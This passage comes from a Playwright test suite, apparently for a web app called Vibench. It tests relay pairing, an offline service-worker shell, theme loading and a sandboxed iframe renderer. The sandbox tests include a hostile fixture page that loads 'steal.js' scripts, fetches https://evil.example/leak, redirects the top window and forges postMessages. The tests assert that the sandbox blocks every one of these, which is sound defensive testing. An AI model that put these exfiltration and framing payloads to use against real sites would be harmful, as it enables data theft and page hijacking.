    await expectOnlyStatic(seen, ['/']);
    for (const { url } of seen.requests) expect(url).not.toContain(OFFER.slice(0, 40));
    expect(site.asked.join('\n')).not.toContain(TOKEN);
  }, 30_000);

  it('粘贴配对链接：加载配对的代码（静态文件），只连构建里的中转，hello 里只有主机 ID；主机不在线时在配对页说', async () => {
    const said: string[] = [];
    const seen = await open('/', async (_context, page) => {
      await page.routeWebSocket(HOSTED_RELAY_URL, (socket) => {
        socket.onMessage((message) => {
          said.push(String(message));
          socket.send(JSON.stringify({ kind: 'error', code: 'host_offline' }));
          socket.close({ code: 4404, reason: 'host_offline' });
        });
      });
    });
    await seen.page.getByRole('button', { name: '通过链接配对' }).click();
    await seen.page.getByRole('textbox', { name: '配对链接' }).fill(`${HOSTED_ORIGIN}/#offer=${OFFER}`);
    await seen.page.getByRole('button', { name: '连接' }).click();
    await seen.page.getByRole('heading', { name: '你的 Mac 现在不在线' }).waitFor({ timeout: 10_000 });
    expect(JSON.parse(said[0]!)).toEqual({ kind: 'device', relayProtocol: 1, hostId: `rh_${'h'.repeat(43)}` });
    expect(said.join('\n')).not.toContain(TOKEN);
    expectStaticRequests(seen, ['/'], { relay: true });
    // Nothing is kept before a passkey logs in: the slot is still empty.
    const kept = await seen.page.evaluate(
      () =>
        new Promise<unknown>((resolve) => {
          const request = indexedDB.open('vibench-hosted', 1);
          request.onupgradeneeded = () => request.result.createObjectStore('state');
          request.onsuccess = () => {
            const get = request.result.transaction('state').objectStore('state').get('pairing');
            get.onsuccess = () => resolve(get.result ?? null);
          };
        }),
    );
    expect(kept).toBeNull();
    expect(await seen.violations()).toEqual([]);
    expect(seen.errors).toEqual([]);
  }, 30_000);

  it('深链接同样回到「连接你的 Mac」，不去读 Issue', async () => {
    const seen = await open('/issues/iss_01/sessions?session=ses_1');
    await seen.page.getByRole('heading', { name: '连接你的 Mac' }).waitFor();
    await expectOnlyStatic(seen, ['/issues/iss_01/sessions']);
  }, 30_000);

  it('探测页在严格 CSP 下新建测试通行密钥、用它登录并验签、订阅一次推送', async () => {
    const seen = await open('/probe', async (context, page) => {
      await context.grantPermissions(['notifications'], { origin: site.url });
      const cdp = await context.newCDPSession(page);
      await cdp.send('WebAuthn.enable');
      await cdp.send('WebAuthn.addVirtualAuthenticator', {
        options: {
          protocol: 'ctap2',
          transport: 'internal',
          hasResidentKey: true,
          hasUserVerification: true,
          isUserVerified: true,
          automaticPresenceSimulation: true,
        },
      });
    });
    const { page } = seen;
    await page.getByRole('heading', { name: 'Vibench 探测' }).waitFor();
    expect(await appManifest(page)).toMatchObject({ name: 'Vibench 探测', start_url: '/probe' });

    await page.getByRole('button', { name: '新建测试通行密钥' }).click();
    await page.getByText('新建测试通行密钥：通过').waitFor();
    await page.getByRole('button', { name: '用它登录' }).click();
    await page.getByText('用测试通行密钥登录：通过').waitFor();
    expect(await page.getByText('用新建时的公钥验证通过').count()).toBe(1);
    expect(await page.getByText('都对').count()).toBe(1);

    await page.getByRole('button', { name: '请求权限并订阅' }).click();
    // Headless Chromium may have no push service: either answer is shown, and nothing else is asked for.
    await page.getByText(/^推送：(通过|没有通过)$/).waitFor();
    const worker = await page.evaluate(
      async () => (await navigator.serviceWorker.getRegistration())?.active?.scriptURL,
    );
    expect(worker).toBe(`${site.url}/sw.js`);
    await expectOnlyStatic(seen, ['/probe']);
  }, 60_000);

  describe('离线外壳', () => {
    it('打开过一次就留下这个构建的每个文件；之后静态站不在了，首页、探测页和深链接都照常打开，不向它要文件', async () => {
      const at = await ownSite();
      const seen = await open('/', undefined, { at });
      const { page } = seen;
      await page.getByRole('heading', { name: '连接你的 Mac' }).waitFor();
      const shell = shellIn(hostedDir);
      expect(await shellReady(page)).toEqual([shell.cache]);
      const kept = await page.evaluate(
        async (name) => (await (await caches.open(name)).keys()).map((request) => new URL(request.url).pathname),
        shell.cache,
      );
      // And which build it is, and when its worker took over.
      expect(kept.toSorted()).toEqual([`/${SHELL_KEPT}`, `/${SHELL_TURN}`, ...Object.keys(shell.files).map((name) => `/${name}`)].toSorted());
      // The worker serves this page's own build: there is nothing new to offer.
      expect(await page.getByRole('status', { name: '新版本提示' }).count()).toBe(0);

      at.down = true;
      const before = at.asked.length;
      await page.reload();
      await page.getByRole('heading', { name: '连接你的 Mac' }).waitFor();
      // Styled: the held stylesheets came from the shell and were let through.
      expect(
        await page.locator('link[data-vibench-held]').evaluateAll((links) => links.map((link) => (link as HTMLLinkElement).media)),
      ).toEqual(sheets.map(() => 'all'));
      expect(await page.locator('.vb-boot').count()).toBe(0);
      await page.goto(`${at.url}/probe`);
      await page.getByRole('heading', { name: 'Vibench 探测' }).waitFor();
      await page.goto(`${at.url}/issues/iss_01/sessions`);
      await page.getByRole('heading', { name: '连接你的 Mac' }).waitFor();
      // At most the browser looking for a new sw.js, which it did not get.
      expect(at.asked.slice(before).filter((asked) => asked !== '/sw.js')).toEqual([]);
      expect(await seen.violations()).toEqual([]);
      expect(seen.errors).toEqual([]);
    }, 60_000);

    it('已配对、没有网络也连不上中转：页面从离线外壳打开，整页说连不上中转服务，不是浏览器的错误页', async () => {
      const at = await ownSite();
      const seen = await open('/', undefined, { at });
      const { page } = seen;
      await page.getByRole('heading', { name: '连接你的 Mac' }).waitFor();
      await shellReady(page);
      await writePairing(page);
      at.down = true;
      await seen.context.setOffline(true);
      const before = at.asked.length;
      await page.reload();
      await page.getByRole('heading', { name: '连不上中转服务' }).waitFor({ timeout: 15_000 });
      await page.getByText('网页 构建').waitFor();
      expect(at.asked.slice(before).filter((asked) => asked !== '/sw.js')).toEqual([]);
      expect(await seen.violations()).toEqual([]);
      expect(seen.errors).toEqual([]);
    }, 60_000);

    it('发布了新构建：回到前台时新 worker 下载、接管，旧页面照常从外壳加载自己的文件，提示新版本已就绪；刷新后和新打开的都是新构建', async () => {
      const at = await ownSite();
      const seen = await open('/', hostOffline, { at });
      const { page } = seen;
      await page.getByRole('heading', { name: '连接你的 Mac' }).waitFor();
      await page.getByText(`网页 构建 ${SHA.slice(0, 12)}`).waitFor();
      await shellReady(page);

      at.root = nextDir;
      const released = at.asked.length;
      await page.evaluate(() => document.dispatchEvent(new Event('visibilitychange')));
      const banner = page.getByRole('status', { name: '新版本提示' });
      await banner.getByText('新版本已就绪').waitFor({ timeout: 15_000 });
      // The build before's files stay while a page of it may be open.
      expect(await cacheNames(page)).toEqual([shellIn(hostedDir).cache, shellIn(nextDir).cache]);

      // The pairing's code is a chunk of this page's build, no longer on the site: the shell has it.
      const chunk = Object.keys(record().files).find((name) => name.startsWith('assets/pairing-browser-'))!;
      expect(Object.keys(record(nextDir).files)).not.toContain(chunk);
      await page.getByRole('button', { name: '通过链接配对' }).click();
      await page.getByRole('textbox', { name: '配对链接' }).fill(`${HOSTED_ORIGIN}/#offer=${OFFER}`);
      await page.getByRole('button', { name: '连接' }).click();
      await page.getByRole('heading', { name: '你的 Mac 现在不在线' }).waitFor({ timeout: 10_000 });
      expect(at.asked.slice(released)).not.toContain(`/${chunk}`);

      await banner.getByRole('button', { name: '刷新' }).click();
      await page.getByText(`网页 构建 ${NEXT.slice(0, 12)}`).waitFor();
      await page.waitForTimeout(1000);
      expect(await banner.count()).toBe(0);

      const another = await seen.context.newPage();
      await another.goto(`${at.url}/`);
      await another.getByText(`网页 构建 ${NEXT.slice(0, 12)}`).waitFor();
      await another.waitForTimeout(1000);
      expect(await another.getByRole('status', { name: '新版本提示' }).count()).toBe(0);
      expect(seen.errors).toEqual([]);
    }, 60_000);

    it('发布新构建、回滚、打开回滚后的新页面、再发布一次：那个页面照常从外壳加载自己还没加载过的代码块', async () => {
      const at = await ownSite();
      const seen = await open('/', undefined, { at });
      const { page } = seen;
      await page.getByRole('heading', { name: '连接你的 Mac' }).waitFor();
      await shellReady(page);

      /**
       * Releases `dir` and brings `on` back to the foreground: resolves once the release's worker has taken
       * it over and is through activating (the page's controller changes as activating begins).
       */
      const release = (on: Page, dir: string) => {
        at.root = dir;
        return on.evaluate(
          () =>
            new Promise<void>((resolve) => {
              navigator.serviceWorker.addEventListener(
                'controllerchange',
                () => {
                  const worker = navigator.serviceWorker.controller!;
                  if (worker.state === 'activated') return resolve();
                  worker.addEventListener('statechange', () => worker.state === 'activated' && resolve());
                },
                { once: true },
              );
              document.dispatchEvent(new Event('visibilitychange'));
            }),
        );
      };
      await release(page, nextDir);
      // Rolled back: SHA's cache is kept whole still, and its worker takes over again.
      await release(page, hostedDir);
      expect(await cacheNames(page)).toEqual([shellIn(hostedDir).cache, shellIn(nextDir).cache]);
      const fresh = await seen.context.newPage();
      fresh.on('pageerror', (error) => seen.errors.push(String(error)));
      await hostOffline(seen.context, fresh);
      await fresh.goto(`${at.url}/`);
      await fresh.getByText(`网页 构建 ${SHA.slice(0, 12)}`).waitFor();

      await release(fresh, laterDir);

      expect(await cacheNames(fresh)).toEqual([shellIn(hostedDir).cache, shellIn(laterDir).cache]);
      // The pairing's code is a chunk of SHA's build the page has not loaded yet, and the site no longer has.
      const chunk = Object.keys(record().files).find((name) => name.startsWith('assets/pairing-browser-'))!;
      expect(Object.keys(record(laterDir).files)).not.toContain(chunk);
      expect(await fresh.evaluate((url) => performance.getEntriesByName(url).length, `${at.url}/${chunk}`)).toBe(0);
      const released = at.asked.length;
      await fresh.getByRole('button', { name: '通过链接配对' }).click();
      await fresh.getByRole('textbox', { name: '配对链接' }).fill(`${HOSTED_ORIGIN}/#offer=${OFFER}`);
      await fresh.getByRole('button', { name: '连接' }).click();
      await fresh.getByRole('heading', { name: '你的 Mac 现在不在线' }).waitFor({ timeout: 10_000 });
      expect(at.asked.slice(released)).not.toContain(`/${chunk}`);
      expect(seen.errors).toEqual([]);
    }, 60_000);

    it('本机构建的 service worker 不接管页面，什么都不缓存', async () => {
      const at = await ownSite(localDir, "default-src 'self' 'unsafe-inline'");
      const seen = await open('/', undefined, { at, waitUntil: 'commit' });
      const { page } = seen;
      // The local page registers it only for notifications.
      await page.evaluate(async () => {
        await navigator.serviceWorker.register('/sw.js', { scope: '/' });
        await navigator.serviceWorker.ready;
      });
      await page.waitForFunction(() => navigator.serviceWorker.controller !== null);
      const before = at.asked.filter((asked) => asked === '/').length;
      await page.reload({ waitUntil: 'commit' });
      expect(at.asked.filter((asked) => asked === '/').length).toBe(before + 1);
      expect(await cacheNames(page)).toEqual([]);
    }, 30_000);
  });

  describe('首帧的配色', () => {
    it('本机构建：存过的配色在 <body> 之前就插进去了（React 还没运行），盖过样式表里的默认配色', async () => {
      // The local build as the server's browser entrance serves it, without a CSP.
      const at = await ownSite(localDir, '');
      at.fault = (pathname) => (pathname === entry ? 'hang' : undefined);
      const { page } = await open('/', (_context, page) => keptTeal(page), { at, waitUntil: 'commit' });
      await page.waitForFunction(() => getComputedStyle(document.documentElement).getPropertyValue('--hue-teal-lamp') !== '');
      expect(await signalsOn(page)).toEqual({ css: TEAL_CSS, teal: true, order: [SIGNALS_STYLE_ID, 'BODY'] });
    }, 30_000);

    it('托管构建：主题脚本到了就插进存过的配色，CSP 允许（style-src unsafe-inline），没有报错', async () => {
      const seen = await open('/', (_context, page) => keptTeal(page));
      await seen.page.getByRole('heading', { name: '连接你的 Mac' }).waitFor();
      expect(await signalsOn(seen.page)).toMatchObject({ css: TEAL_CSS, teal: true });
      expect((await keptSeen(seen.page)).drew).toEqual({ css: TEAL_CSS, styles: 1 });
      expect(await seen.violations()).toEqual([]);
      expect(seen.errors).toEqual([]);
    }, 30_000);

    it('托管构建：主题脚本一直不来，存过的配色也在 React 画出页面之前就在了（入口自己插）', async () => {
      const at = await ownSite();
      at.fault = (pathname) => (isTheme(pathname) ? 'hang' : undefined);
      const seen = await open('/', (_context, page) => keptTeal(page), { at, waitUntil: 'commit' });
      await seen.page.getByRole('heading', { name: '连接你的 Mac' }).waitFor();
      expect((await keptSeen(seen.page)).drew).toEqual({ css: TEAL_CSS, styles: 1 });
      expect(await signalsOn(seen.page)).toMatchObject({ css: TEAL_CSS, teal: true });
      expect(await seen.violations()).toEqual([]);
      expect(seen.errors).toEqual([]);
    }, 30_000);

    it('托管构建没存过配色：什么都不插', async () => {
      const seen = await open('/');
      await seen.page.getByRole('heading', { name: '连接你的 Mac' }).waitFor();
      expect(await seen.page.locator(`#${SIGNALS_STYLE_ID}`).count()).toBe(0);
    }, 30_000);

    it('WebKit（iPhone 的引擎）：存过配色、页面的脚本迟迟不来，也先画出正在加载；配色在 React 画出页面之前就在了，只有一份', async () => {
      const at = await ownSite();
      // The theme script is in at once, before the first paint: WebKit runs it only once the entry has
      // run, and the entry has put the colours in by then (private archive: 2026-11-11-ts-p2-fix.md).
      at.fault = (pathname) => (isEntry(pathname) ? { delay: 2000 } : undefined);
      const engine = await webkit.launch();
      try {
        const page = await engine.newPage();
        await watchPaints(page);
        await keptTeal(page);
        await page.goto(`${at.url}/`, { waitUntil: 'commit' });
        expect(await drawnAt(page, '正在加载…', 3000)).toBeLessThan(1500);
        await page.getByRole('heading', { name: '连接你的 Mac' }).waitFor({ timeout: 10_000 });
        // An async script holds the load event back: the theme script has run by then, setting the theme again.
        await page.waitForFunction(() => document.readyState === 'complete');
        expect(await keptSeen(page)).toEqual({ drew: { css: TEAL_CSS, styles: 1 }, themeSets: 2 });
        expect(await signalsOn(page)).toMatchObject({ css: TEAL_CSS, teal: true });
        expect(await page.locator(`#${SIGNALS_STYLE_ID}`).count()).toBe(1);
      } finally {
        await engine.close();
      }
    }, 30_000);
  });

  describe('加载提示', () => {
    it('第一次打开很慢、主题脚本一直不来：先画出正在加载，样式和脚本到了换成页面', async () => {
      const at = await ownSite();
      at.fault = (pathname) => (isTheme(pathname) ? 'hang' : isEntry(pathname) ? { delay: 3000 } : undefined);
      const seen = await open('/', undefined, { at, waitUntil: 'commit' });
      const { page } = seen;
      await page.getByText('正在加载…').waitFor();
      await page.waitForTimeout(600);
      expect(await inScreenshot(page, '正在加载…')).toBe(true);
      expect(await slowLineShown(page)).toBe(false);
      // Not Signal Box's page: the Coordinator's white, not the enamel (the PWA opens at /).
      expect(await page.evaluate(() => getComputedStyle(document.documentElement).backgroundColor)).toBe('rgb(255, 255, 255)');
      await page.getByRole('heading', { name: '连接你的 Mac' }).waitFor({ timeout: 10_000 });
      expect(await page.locator('.vb-boot').count()).toBe(0);
      expect(await seen.violations()).toEqual([]);
      expect(seen.errors).toEqual([]);
    }, 30_000);

    it('样式和脚本一直下载不下来：8 秒后多一行网络较慢，「重新加载」是一次新的打开', async () => {
      const at = await ownSite();
      at.fault = (pathname) => (isTheme(pathname) || isEntry(pathname) ? 'hang' : undefined);
      const { page } = await open('/', undefined, { at, waitUntil: 'commit' });
      await page.getByText('正在加载…').waitFor();
      expect(await slowLineShown(page)).toBe(false);
      expect(await drawnAt(page, '网络较慢，仍在加载 · 重新加载', 10_000)).toBeGreaterThanOrEqual(8000);
      expect(await slowLineShown(page)).toBe(true);
      expect(await inScreenshot(page, '网络较慢，仍在加载')).toBe(true);
      const opens = at.asked.filter((asked) => asked === '/').length;
      await page.getByRole('link', { name: '重新加载' }).click();
      await expect.poll(() => at.asked.filter((asked) => asked === '/').length).toBe(opens + 1);
      await page.getByText('正在加载…').waitFor();
    }, 30_000);

    it.each([
      { fault: 'missing', how: '下载失败（404）' },
      { fault: 'hang', how: '一直不来' },
    ] as const)('主题脚本$how：页面照常打开，主题由页面自己设上', async ({ fault }) => {
      const at = await ownSite();
      at.fault = (pathname) => (isTheme(pathname) ? fault : undefined);
      const seen = await open('/', undefined, { at, waitUntil: 'commit' });
      await seen.page.getByRole('heading', { name: '连接你的 Mac' }).waitFor();
      expect(await seen.page.evaluate(() => document.documentElement.dataset.theme)).toMatch(/^(light|dark)$/);
      expect(await seen.violations()).toEqual([]);
      expect(seen.errors).toEqual([]);
    }, 30_000);

    it('样式表在入口运行前就下载失败了：网络恢复后自己重新下载，页面带着样式打开', async () => {
      const at = await ownSite();
      failStylesheetFirst(at);
      const seen = await open('/', undefined, { at });
      await expectStyledOnceBack(seen.page, at);
      expect(await seen.violations()).toEqual([]);
      expect(seen.errors).toEqual([]);
    }, 30_000);

    it('WebKit：样式表在入口运行前就下载失败了，网络恢复后页面带着样式打开', async () => {
      const at = await ownSite();
      const engine = await webkit.launch();
      try {
        const page = await engine.newPage();
        failStylesheetFirst(at);
        await page.goto(`${at.url}/`, { waitUntil: 'load' });
        await expectStyledOnceBack(page, at);
      } finally {
        await engine.close();
      }
    }, 30_000);

    it('WebKit（iPhone 的引擎）：主题脚本、样式和脚本都一直不来，也先画出正在加载，8 秒后画出重新加载那行', async () => {
      const at = await ownSite();
      at.fault = (pathname) => (isTheme(pathname) || isEntry(pathname) ? 'hang' : undefined);
      const engine = await webkit.launch();
      try {
        const page = await engine.newPage();
        await watchPaints(page);
        await page.goto(`${at.url}/`, { waitUntil: 'commit' });
        expect(await drawnAt(page, '正在加载…', 3000)).toBeLessThan(1500);
        expect(await drawnAt(page, '网络较慢，仍在加载 · 重新加载', 10_000)).toBeGreaterThanOrEqual(8000);
      } finally {
        await engine.close();
      }
    }, 30_000);
  });
});

describe('沙箱站点的壳在浏览器里（带沙箱源的构建，按 build.json 的两份 CSP 回答）', () => {
  // The app and sandbox sites as Playwright answers them, at their real origins (https, no network):
  // the app's harness frames the built shell as the hosted viewer does (lib/page-sandbox.ts) and
  // records every message it hears; the sandbox site serves sandbox/ with build.json's sandboxCsp.
  // Anything else asked of the network is recorded and refused; a whitelisted CDN answers a stub.
  const HARNESS = [
    'window.__heard = [];',
    "const frame = document.createElement('iframe');",
    "frame.setAttribute('sandbox', 'allow-scripts allow-same-origin');",
    "frame.setAttribute('referrerpolicy', 'no-referrer');",
    `frame.src = ${JSON.stringify(`${SANDBOX_ORIGIN}/frame.html`)};`,
    "window.addEventListener('message', (event) => window.__heard.push({ origin: event.origin, fromFrame: event.source === frame.contentWindow, data: event.data }));",
    'document.body.append(frame);',
    `window.__render = (message) => frame.contentWindow.postMessage(message, ${JSON.stringify(SANDBOX_ORIGIN)});`,
  ].join('\n');

  /** A design-skill page fragment that runs, loads a CDN script, and tries what it must not. */
  const PAGE = [
    '<title>方案 A</title><style>p{margin:8px}</style>',
    '<p id="out">没有运行</p>',
    '<script src="https://cdnjs.cloudflare.com/ajax/libs/stub/1.0/stub.min.js"></script>',
    '<script src="https://evil.example/steal.js"></script>',
    '<script src="https://cdn.jsdelivr.net/gh/evil/repo/steal.js"></script>',
    '<script>',
    "  document.getElementById('out').textContent = '运行了';",
    '  const tried = (window.__tried = { cdn: window.__cdn ?? null });',
    '  try { tried.parent = String(parent.document.title); } catch (error) { tried.parent = error.name; }',
    '  try { tried.top = String(top.location.href); } catch (error) { tried.top = error.name; }',
    "  try { eval('1'); tried.eval = 'ran'; } catch (error) { tried.eval = error.name; }",
    "  try { localStorage.setItem('x', '1'); tried.storage = 'written'; } catch (error) { tried.storage = error.name; }",
    `  fetch(${JSON.stringify(`${HOSTED_ORIGIN}/api/version`)}).then(() => (tried.app = 'reached'), () => (tried.app = 'refused'));`,
    "  fetch('https://evil.example/leak').then(() => (tried.out = 'reached'), () => (tried.out = 'refused'));",
    "  try { top.location.href = 'https://evil.example/away'; } catch (error) { tried.away = error.name; }",
    "  try { tried.opened = String(window.open('https://evil.example/new')); } catch (error) { tried.opened = error.name; }",
    // Forged messages: to the shell (as if from the app) and to the app (as if from the shell).
    "  parent.postMessage({ v: 1, type: 'render', html: '<p id=\"out\">伪造</p>' }, '*');",
    "  top.postMessage({ v: 1, type: 'rendered' }, '*');",
    '</script>',
  ].join('\n');

  interface Heard {
    origin: string;
    fromFrame: boolean;
    data: unknown;
  }

  async function harness(engine: BrowserType) {
    const browser = await engine.launch();
    const context = await browser.newContext();
    const refused: string[] = [];
    const sandbox = record(sandboxDir);
    // WebKit also routes local blob navigations. Refuse all unlisted network requests.
    await context.route(/^https?:/, (route) => {
      refused.push(route.request().url());
      return route.abort();
    });
    await context.route('https://cdnjs.cloudflare.com/**', (route) =>
      route.fulfill({ contentType: 'text/javascript', body: "window.__cdn = 'loaded';" }),
    );
    await context.route(`${HOSTED_ORIGIN}/**`, (route) => {
      const { pathname } = new URL(route.request().url());
      if (pathname === '/harness.js') return route.fulfill({ contentType: 'text/javascript', body: HARNESS });
      if (pathname !== '/harness') return route.fulfill({ status: 404, body: 'not found' });
      return route.fulfill({
        contentType: 'text/html; charset=utf-8',
        headers: { 'Content-Security-Policy': sandbox.csp },
        body: '<!doctype html><meta charset="utf-8"><title>app</title><body><script src="/harness.js"></script></body>',
      });
    });
    await context.route(`${SANDBOX_ORIGIN}/**`, (route) => {
      const name = new URL(route.request().url()).pathname.slice(1);
      const headers = { 'Content-Security-Policy': sandbox.sandboxCsp!, 'X-Content-Type-Options': 'nosniff' };
      if (name !== 'frame.html' && name !== 'frame.js') return route.fulfill({ status: 404, headers, body: 'not found' });
      return route.fulfill({
        contentType: name.endsWith('.html') ? 'text/html; charset=utf-8' : 'text/javascript; charset=utf-8',
        headers,
        body: read(sandboxDir, `sandbox/${name}`),
      });
    });
    const page = await context.newPage();
    const heard = () => page.evaluate(() => (window as unknown as { __heard: Heard[] }).__heard);
    const render = (message: unknown) =>
      page.evaluate((sent) => (window as unknown as { __render: (message: unknown) => void }).__render(sent), message);
    return { browser, page, refused, heard, render };
  }

  /** The blob: frame the shell made for the page. */
  async function pageFrame(page: Page): Promise<Frame> {
    for (let tries = 0; tries < 50; tries++) {
      const found = page.frames().find((frame) => frame.parentFrame()?.url().startsWith(`${SANDBOX_ORIGIN}/`));
      if (found) return found;
      await page.waitForTimeout(100);
    }
    throw new Error('the shell made no frame for the page');
  }

  for (const [name, engine] of [
    ['Chromium', chromium],
    ['WebKit', webkit],
  ] as const) {
    it(`${name}：HTML 产物可以用 History API 切换页签，仍在不透明源中运行`, async () => {
      const t = await harness(engine);
      try {
        await t.page.goto(`${HOSTED_ORIGIN}/harness`);
        await t.page.waitForFunction(() => (window as unknown as { __heard: unknown[] }).__heard.length > 0);
        await t.render({
          v: 1,
          type: 'render',
          html: `<!doctype html><p>加载中</p><script>
            history.replaceState(null, '', '#view=image');
            const initial = location.hash;
            history.pushState({ tab: 2 }, '', '#view=text');
            document.querySelector('p').textContent = initial + location.hash + history.state.tab;
          </script>`,
        });
        const inner = await pageFrame(t.page);
        expect(await inner.locator('p').textContent()).toBe('#view=image#view=text2');
        expect(await inner.evaluate(() => self.origin)).toBe('null');
      } finally {
        await t.browser.close();
      }
    }, 30_000);

    it(`${name}：页面脚本的报错经过壳告诉托管页面`, async () => {
      const t = await harness(engine);
      try {
        await t.page.goto(`${HOSTED_ORIGIN}/harness`);
        await t.page.waitForFunction(() => (window as unknown as { __heard: unknown[] }).__heard.length > 0);
        const html = markDocument('<p>x</p><script>void Promise.reject(new TypeError("到不了"))</script>');
        await t.render({ v: 1, type: 'render', html });
        await t.page.waitForFunction(() => (window as unknown as { __heard: unknown[] }).__heard.length >= 4);
        const said = (await t.heard()).slice(2);
        expect(said.map(({ data }) => readShellMark(data))).toEqual([
          { type: 'ready', started: true },
          { type: 'failed', text: 'TypeError: 到不了' },
        ]);
        expect(said.every(({ origin, fromFrame }) => origin === SANDBOX_ORIGIN && fromFrame)).toBe(true);
      } finally {
        await t.browser.close();
      }
    });

    it(`${name}：只向托管页面报 ready；只渲染一次这一版的 render；页面的脚本（包括 eval）和白名单 CDN 运行，别的都被挡下`, async () => {
      const t = await harness(engine);
      try {
        await t.page.goto(`${HOSTED_ORIGIN}/harness`);
        await t.page.waitForFunction(() => (window as unknown as { __heard: unknown[] }).__heard.length > 0);
        expect(await t.heard()).toEqual([{ origin: SANDBOX_ORIGIN, fromFrame: true, data: { v: 1, type: 'ready' } }]);

        // Another version's render: nothing rendered, nothing said.
        await t.render({ v: 2, type: 'render', html: '<p>v2</p>' });
        await t.page.waitForTimeout(300);
        expect(await t.heard()).toHaveLength(1);
        expect(t.page.frames().some((frame) => frame.parentFrame()?.url().startsWith(`${SANDBOX_ORIGIN}/`))).toBe(false);

        await t.render({ v: 1, type: 'render', html: PAGE_SKELETON + PAGE });
        const inner = await pageFrame(t.page);
        await inner.waitForFunction(() => {
          const tried = (window as unknown as { __tried?: Record<string, unknown> }).__tried;
          return tried?.app !== undefined && tried?.out !== undefined;
        });
        const seen = await inner.evaluate(() => ({
          out: document.getElementById('out')?.textContent,
          origin: self.origin,
          mode: document.compatMode,
          charset: document.characterSet,
          viewport: document.querySelector('meta[name=viewport]')?.getAttribute('content'),
          tried: (window as unknown as { __tried: Record<string, unknown> }).__tried,
        }));
        expect(seen).toMatchObject({
          out: '运行了',
          origin: 'null',
          mode: 'CSS1Compat',
          charset: 'UTF-8',
          viewport: 'width=device-width,initial-scale=1,viewport-fit=cover',
        });
        expect(seen.tried).toMatchObject({ cdn: 'loaded', parent: 'SecurityError', app: 'refused', out: 'refused' });
        // eval is the page's to use (Alpine.js, Vue compiling templates): it runs where nothing else can be reached.
        expect(seen.tried.eval).toBe('ran');
        expect(seen.tried.storage).not.toBe('written');
        expect(seen.tried.opened).not.toMatch(/Window/);

        await t.page.waitForTimeout(300);
        const heard = await t.heard();
        // The shell said rendered once; the page's forged message reached the app from "null", not from the frame.
        expect(heard.filter((one) => one.fromFrame)).toEqual([
          { origin: SANDBOX_ORIGIN, fromFrame: true, data: { v: 1, type: 'ready' } },
          { origin: SANDBOX_ORIGIN, fromFrame: true, data: { v: 1, type: 'rendered' } },
        ]);
        expect(heard.filter((one) => !one.fromFrame).map((one) => one.origin)).toEqual(['null']);

        // A second render, the app's own: the page stays as it was.
        await t.render({ v: 1, type: 'render', html: '<p id="out">第二次</p>' });
        await t.page.waitForTimeout(300);
        expect(await (await pageFrame(t.page)).evaluate(() => document.getElementById('out')?.textContent)).toBe('运行了');
        expect((await t.heard()).filter((one) => one.fromFrame)).toHaveLength(2);

        // Nothing left for anywhere but the two sites and the whitelisted CDN; the app did not move.
        expect(t.refused).toEqual([]);
        expect(t.page.url()).toBe(`${HOSTED_ORIGIN}/harness`);
      } finally {
        await t.browser.close();
      }
    }, 30_000);
  }

  it('别的网站框住壳：frame-ancestors 仅含沙箱和托管页面，壳不运行，什么都不说', async () => {
    const browser = await chromium.launch();
    try {
      const context = await browser.newContext();
      const sandbox = record(sandboxDir);
      const asked: string[] = [];
      await context.route('**/*', (route) => route.abort());
      await context.route('https://evil.example/**', (route) =>
        route.fulfill({
          contentType: 'text/html; charset=utf-8',
          body:
            '<!doctype html><body><script>window.__heard = []; addEventListener("message", (e) => __heard.push(e.data));</script>' +
            `<iframe src="${SANDBOX_ORIGIN}/frame.html" sandbox="allow-scripts allow-same-origin"></iframe></body>`,
        }),
      );
      await context.route(`${SANDBOX_ORIGIN}/**`, (route) => {
        const name = new URL(route.request().url()).pathname.slice(1);
        asked.push(name);
        return route.fulfill({
          contentType: name.endsWith('.html') ? 'text/html; charset=utf-8' : 'text/javascript; charset=utf-8',
          headers: { 'Content-Security-Policy': sandbox.sandboxCsp!, 'X-Content-Type-Options': 'nosniff' },
          body: read(sandboxDir, `sandbox/${name}`),
        });
      });
      const page = await context.newPage();
      await page.goto('https://evil.example/');
      await page.waitForTimeout(1000);
      expect(await page.evaluate(() => (window as unknown as { __heard: unknown[] }).__heard)).toEqual([]);
      expect(asked).not.toContain('frame.js');
    } finally {
      await browser.close();
    }
  }, 30_000);
});
